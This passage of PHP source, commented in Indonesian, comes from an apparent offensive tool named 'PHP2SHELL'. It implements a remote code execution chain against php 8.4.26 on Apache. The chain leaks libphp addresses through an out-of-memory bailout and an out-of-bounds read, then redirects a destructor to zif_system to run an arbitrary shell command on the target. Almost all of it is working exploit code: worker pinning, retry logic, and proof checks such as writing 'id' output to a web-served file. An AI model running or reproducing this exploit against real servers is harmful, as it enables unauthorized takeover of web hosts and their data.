        return $a < $b ? -1 : ($a > $b ? 1 : 0);
    });
    $mains = [];
    foreach ($cands as $bk => $c) {
        $delta = $lib - $bk;
        if ($delta >= $prof['delta_min'] && $delta <= $prof['delta_max']) $mains[] = $bk;
        if (count($mains) >= 3) break;
    }
    $top = [];
    $n = 0;
    foreach ($buckets as $bk => $c) { $top[] = ['base' => $bk, 'count' => $c]; if (++$n >= 6) break; }
    return [
        'ok' => true, 'decoded' => $len, 'dtor' => $zdtor, 'dtor_count' => $dtorN,
        'libphp' => $lib, 'id_bucket' => $id_bucket, 'buckets' => $top, 'mains' => $mains,
        'cand_counts' => $cands, 'ptr_count' => array_sum($counts), 'distinct' => count($counts),
    ];
}

// ------------------------------------------------------------------ runner

function p2s_fetch_proof(Http $h, $fetchUrl, $baseline) {
    if ($fetchUrl === null || $fetchUrl === '') return null;
    $r = $h->request($fetchUrl);
    $code = (int) ($r['code'] ?? 0);
    $body = (string) ($r['body'] ?? '');
    if ($code !== 200 || $body === '') return null;
    if ($baseline !== null && (int) $baseline['code'] === 200 && $baseline['body'] === $body) return null;
    return ['code' => $code, 'body' => $body];
}

/**
 * Jalankan chain penuh. Return array hasil (ok, stage, attempts/history, leak info, proof, error).
 */
function p2s_run(Http $h, array $prof, array $opts) {
    $t = p2s_target($h);
    $timeout = max(5, (int) ($opts['timeout'] ?? 20));
    $tA1 = max(60, $timeout * 3);
    $tB1 = max(120, $timeout * 6);
    $retries = max(1, (int) ($opts['retries'] ?? 3));
    $workers = isset($opts['workers']) && $opts['workers'] !== null ? (int) $opts['workers'] : (int) ($prof['workers'] ?? 150);
    if (PHP_INT_SIZE < 8) {
        return ['ok' => false, 'stage' => 'args', 'error' => 'butuh PHP 64-bit (pack P / pointer 8 byte); PHP ini ' . PHP_INT_SIZE * 8 . '-bit', 'history' => []];
    }
    $cmd = isset($opts['cmd']) && $opts['cmd'] !== null && $opts['cmd'] !== '' ? (string) $opts['cmd'] : 'id';
    if (strlen($cmd) > 200) {
        return ['ok' => false, 'stage' => 'args', 'error' => 'cmd ' . strlen($cmd) . ' byte > 200 byte (batas fake zend_string di carrier 384B); pakai indirection mis. sh /tmp/c atau tulis file dulu', 'history' => []];
    }
    if (strpos($cmd, "\0") !== false) return ['ok' => false, 'stage' => 'args', 'error' => 'cmd mengandung NUL', 'history' => []];
    $zif = $prof['off']['zif']; $dtor = $prof['off']['dtor']; $htdata = $prof['off']['htdata'];
    if (isset($opts['zif_offset']) && $opts['zif_offset'] !== null && $opts['zif_offset'] !== '') { $v = p2s_hex($opts['zif_offset']); if ($v === null) return ['ok' => false, 'stage' => 'args', 'error' => 'zif-offset bukan hex valid', 'history' => []]; $zif = $v; }
    if (isset($opts['dtor_offset']) && $opts['dtor_offset'] !== null && $opts['dtor_offset'] !== '') { $v = p2s_hex($opts['dtor_offset']); if ($v === null) return ['ok' => false, 'stage' => 'args', 'error' => 'dtor-offset bukan hex valid', 'history' => []]; $dtor = $v; }
    if (isset($opts['htdata_offset']) && $opts['htdata_offset'] !== null && $opts['htdata_offset'] !== '') { $v = p2s_hex($opts['htdata_offset']); if ($v === null) return ['ok' => false, 'stage' => 'args', 'error' => 'htdata-offset bukan hex valid', 'history' => []]; $htdata = $v; }
    $prof['off'] = ['zif' => $zif, 'dtor' => $dtor, 'htdata' => $htdata];
    $offsetOverride = $zif !== 0x465370 || $dtor !== 0x65eb60 || $htdata !== 0xf8398;

    $probe = !empty($opts['probe']);
    $fetchUrl = null;
    if (!empty($opts['fetch'])) {
        $fetchUrl = (string) $opts['fetch'];
        if ($fetchUrl[0] === '/') $fetchUrl = $h->abs($fetchUrl);
    }
    $baseline = null;
    if ($fetchUrl !== null && !$probe) {
        $r0 = $h->request($fetchUrl);
        $baseline = ['code' => (int) ($r0['code'] ?? 0), 'body' => (string) ($r0['body'] ?? '')];
        dim('baseline proof ' . $fetchUrl . ': HTTP ' . $baseline['code'] . ' (' . strlen($baseline['body']) . ' B)');
    }

    $res = [
        'target' => $t['base'], 'path' => $t['path'], 'profile' => $prof['name'], 'chain' => $prof['chain'],
        'cmd' => $cmd, 'probe' => $probe, 'fetch' => $fetchUrl, 'baseline' => $baseline,
        'offsets' => $prof['off'], 'offset_override' => $offsetOverride,
        'workers' => $workers, 'tries' => $retries, 'history' => [],
        'ok' => false, 'stage' => 'start', 'error' => null, 'blind' => false,
    ];

    $holders = p2s_pin_workers($t, $workers);
    if ($workers > 1) {
        ok('worker pin: nahan ' . count($holders) . '/' . ($workers - 1) . ' koneksi (MaxRequestWorkers ~' . $workers . ')');
        if (count($holders) < $workers - 1) warn('holder cuma ' . count($holders) . '/' . ($workers - 1) . ' — pool mungkin lebih kecil (coba --workers N)');
    } else {
        dim('worker pin: off (--workers 1) — cuma cocok kalau pool/prefork target 1 worker');
    }

    $done = false;
    for ($attempt = 1; $attempt <= $retries && !$done; $attempt++) {
        $hrec = ['attempt' => $attempt];
        say(col('  [*]', 'c'), 'try ' . $attempt . '/' . $retries . ': warm + A1 (END-cleanup send_cookie OOM, chunked)', 'bone');
        p2s_warm($t);
        $rA = p2s_send_a1($t, $prof, $tA1);
        $stA = p2s_status_code($rA['raw']);
        $hrec['a1_code'] = $stA;
        $hrec['a1_bytes'] = strlen($rA['raw']);
        if ($stA === 500) {
            ok('A1: HTTP 500 (headers-only ' . strlen($rA['raw']) . ' B) -> OOM bailout kena');
        } elseif ($stA > 0) {
            warn('A1: HTTP ' . $stA . ' (biasanya 500 = OOM; lanjut coba B1)');
        } else {
            warn('A1: tidak ada respons (' . ($rA['error'] ?: 'koneksi putus') . ') — worker mungkin mati; lanjut coba B1');
        }
        usleep(200000);

        say(col('  [*]', 'c'), 'try ' . $attempt . '/' . $retries . ': B1 (stale-id OOB read, chunked ~33MB)', 'bone');
        $rB = p2s_send_b1($t, $prof, $tB1);
        $stB = p2s_status_code($rB['raw']);
        $hrec['b1_code'] = $stB;
        $hrec['b1_bytes'] = strlen($rB['raw']);
        $leak = p2s_parse_leak($rB['raw'], $prof);
        if (!$leak['ok']) {
            $hrec['stage'] = 'leak';
            $hrec['error'] = $leak['error'];
            $res['history'][] = $hrec;
            warn('B1: leak gagal — ' . $leak['error']);
            $res['stage'] = 'leak';
            $res['error'] = $leak['error'];
            continue;
        }
        $hrec['decoded'] = $leak['decoded'];
        $hrec['dtor'] = $leak['dtor'];
        $hrec['libphp'] = $leak['libphp'];
        $hrec['mains'] = $leak['mains'];
        ok('B1: decoded=' . $leak['decoded'] . ' B, ' . $leak['distinct'] . ' pointer unik; zval_ptr_dtor=' . sprintf('0x%x', $leak['dtor'])
            . ' (' . $leak['dtor_count'] . 'x) -> libphp=' . sprintf('0x%x', $leak['libphp']));
        $bk = [];
        foreach ($leak['buckets'] as $b) $bk[] = sprintf('0x%x:%d', $b['base'], $b['count']);
        dim('bucket 2MiB: ' . implode('  ', $bk));
        $res['leak'] = $leak;
        $res['libphp'] = $leak['libphp'];
        if (!$leak['mains']) {
            $hrec['stage'] = 'leak-delta';
            $hrec['error'] = 'tidak ada kandidat main chunk yang lolos delta check';
            $res['history'][] = $hrec;
            warn('B1: tidak ada kandidat main chunk yang lolos delta ' . sprintf('0x%x..0x%x', $prof['delta_min'], $prof['delta_max'])
                . ' — window leak bukan generasi yang bener, ulang A1+B1');
            $res['stage'] = 'leak-delta';
            $res['error'] = $hrec['error'];
            continue;
        }
        $res['stage'] = 'leak-ok';
        if ($probe) {
            $hrec['stage'] = 'probe';
            $res['history'][] = $hrec;
            $res['ok'] = true;
            $res['stage'] = 'probe';
            $res['probe_info'] = ['libphp' => $leak['libphp'], 'mains' => $leak['mains'], 'zif_system' => $leak['libphp'] + $zif];
            $done = true;
            break;
        }
        $zifAddr = $leak['libphp'] + $zif;
        foreach ($leak['mains'] as $main) {
            $S = $main + $htdata;
            say(col('  [*]', 'c'), 'A2 + B2: main=' . sprintf('0x%x', $main) . ' S=' . sprintf('0x%x', $S) . ' zif_system=' . sprintf('0x%x', $zifAddr), 'bone');
            $bodyA2 = p2s_a2_body($prof);
            $rA2 = p2s_post_plain($t, $t['path'], $bodyA2, $tA1);
            $stA2 = p2s_status_code($rA2['raw']);
            unset($bodyA2);
            usleep(200000);
            $bodyB2 = p2s_b2_body($prof, $S, $zifAddr, $cmd);
            $rB2 = p2s_post_plain($t, $t['path'], $bodyB2, max(60, $timeout * 2));
            $stB2 = p2s_status_code($rB2['raw']);
            unset($bodyB2);
            $hrec['a2_code'] = $stA2;
            $hrec['b2_code'] = $stB2;
            $hrec['main'] = $main;
            $hrec['S'] = $S;
            $hrec['zif_system'] = $zifAddr;
            usleep(600000);
            if ($fetchUrl === null) {
                // tanpa --fetch: gak ada bukti independen; jangan ngaku sukses
                $hrec['stage'] = 'blind';
                $res['history'][] = $hrec;
                $res['blind'] = true;
                $res['stage'] = 'blind';
                $res['error'] = 'cmd dikirim (blind) — tanpa --fetch eksekusi tidak terverifikasi';
                $res['ok'] = false;
                $done = true;
                break;
            }
            $deadline = microtime(true) + 5.0;
            $proof = null;
            while (true) {
                $proof = p2s_fetch_proof($h, $fetchUrl, $baseline);
                if ($proof !== null || microtime(true) >= $deadline) break;
                usleep(250000);
            }
            if ($proof !== null) {
                $hrec['stage'] = 'proof';
                $res['history'][] = $hrec;
                $res['ok'] = true;
                $res['stage'] = 'proof';
                $res['main'] = $main;
                $res['S'] = $S;
                $res['zif_system'] = $zifAddr;
                $res['proof'] = $proof;
                $res['proof_url'] = $fetchUrl;
                $done = true;
                break;
            }
            warn('kandidat main=' . sprintf('0x%x', $main) . ' gagal (A2 HTTP ' . $stA2 . ', B2 HTTP ' . $stB2 . ', belum ada proof)');
            $hrec['stage'] = 'candidate-fail';
        }
        $res['history'][] = $hrec;
    }
    foreach ($holders as $s) { @fclose($s); }
    if (!$res['ok'] && $res['history']) {
        $last = $res['history'][count($res['history']) - 1];
        if (!empty($last['error'])) $res['error'] = $last['error'];
    }
    return $res;
}

/** tampilkan hasil chain */
function print_p2s(array $res, array $prof) {
    $off = $res['offsets'] ?? $prof['off'];
    head('PHP2SHELL — HASIL');
    dim('profil ' . $prof['name'] . ' · chain ' . $prof['chain'] . ' · target path ' . ($res['path'] ?? '?') . ' · workers ' . ($res['workers'] ?? '?'));
    dim('offset zif=' . sprintf('0x%x', $off['zif']) . ' dtor=' . sprintf('0x%x', $off['dtor']) . ' htdata=' . sprintf('0x%x', $off['htdata'])
        . (!empty($res['offset_override']) ? ' (override manual — di luar profil!)' : ' (dari profil)'));
    if (!empty($res['libphp'])) dim('libphp=' . sprintf('0x%x', $res['libphp']));
    if (($res['stage'] ?? '') === 'probe') {
        ok('probe selesai: OOM + OOB leak kebukti (decoded ' . (int) ($res['leak']['decoded'] ?? 0) . ' B); RCE belum dicoba (--probe)');
        if (!empty($res['probe_info']['mains'])) {
            $ms = [];
            foreach ($res['probe_info']['mains'] as $m) $ms[] = sprintf('0x%x', $m);
            dim('kandidat main chunk: ' . implode(', ', $ms) . ' -> zif_system=' . sprintf('0x%x', $res['probe_info']['zif_system']));
        }
        return;
    }
    if (!empty($res['ok'])) {
        ok('RCE terkonfirmasi (proof berubah di ' . ($res['proof_url'] ?? '?') . ')');
        say(col('   main     : ', 'br'), sprintf('0x%x', $res['main'] ?? 0) . '  S=' . sprintf('0x%x', $res['S'] ?? 0) . '  zif_system=' . sprintf('0x%x', $res['zif_system'] ?? 0), 'w');
        say(col('   cmd      : ', 'br'), (string) ($res['cmd'] ?? ''), 'w');
        $pb = (string) ($res['proof']['body'] ?? '');
        if (strlen($pb) > 400) $pb = substr($pb, 0, 400) . '...';
        say(col('   proof    : ', 'br'), trim($pb), 'g');
        bbhx_box('ACCESS GRANTED', [
            'rce' => 'php2shell ' . $prof['name'],
            'main' => sprintf('0x%x', $res['main'] ?? 0),
            'cmd' => (string) ($res['cmd'] ?? ''),
            'proof' => $res['proof_url'] ?? '',
        ], 'g');
        return;
    }
    if (!empty($res['blind'])) {
        warn('chain selesai TAPI blind: command sudah dikirim lewat pDestructor=zif_system, tapi tanpa --fetch eksekusi tidak bisa dibuktikan');
        dim('tambah --fetch URL yang diisi command, mis.: --cmd "id>/var/www/html/p.txt" --fetch http://site/p.txt');
        return;
    }
    bad('belum berhasil: tahap ' . ($res['stage'] ?? '?') . ' — ' . ($res['error'] ?? '?'));
    $n = 0;
    foreach ((array) ($res['history'] ?? []) as $hr) {
        if ($n++ >= 12) { dim('... (' . (count($res['history']) - 12) . ' attempt lain)'); break; }
        $line = 'try ' . ($hr['attempt'] ?? '?') . ': ';
        $parts = [];
        foreach (['a1_code', 'b1_code', 'b2_code'] as $k) if (isset($hr[$k])) $parts[] = $k . '=' . $hr[$k];
        if (isset($hr['decoded'])) $parts[] = 'decoded=' . $hr['decoded'];
        if (!empty($hr['error'])) $parts[] = $hr['error'];
        $line .= implode(' · ', $parts);
        dim($line);
    }
    dim('catatan: cek bentuk request/profil (harus build exact php:8.4.26-apache, mod_php prefork, php.ini-production, memory_limit=128M, display_errors=Off); kalau worker sempat crash, tunggu respawn / restart Apache lalu coba --retries lagi.');
}
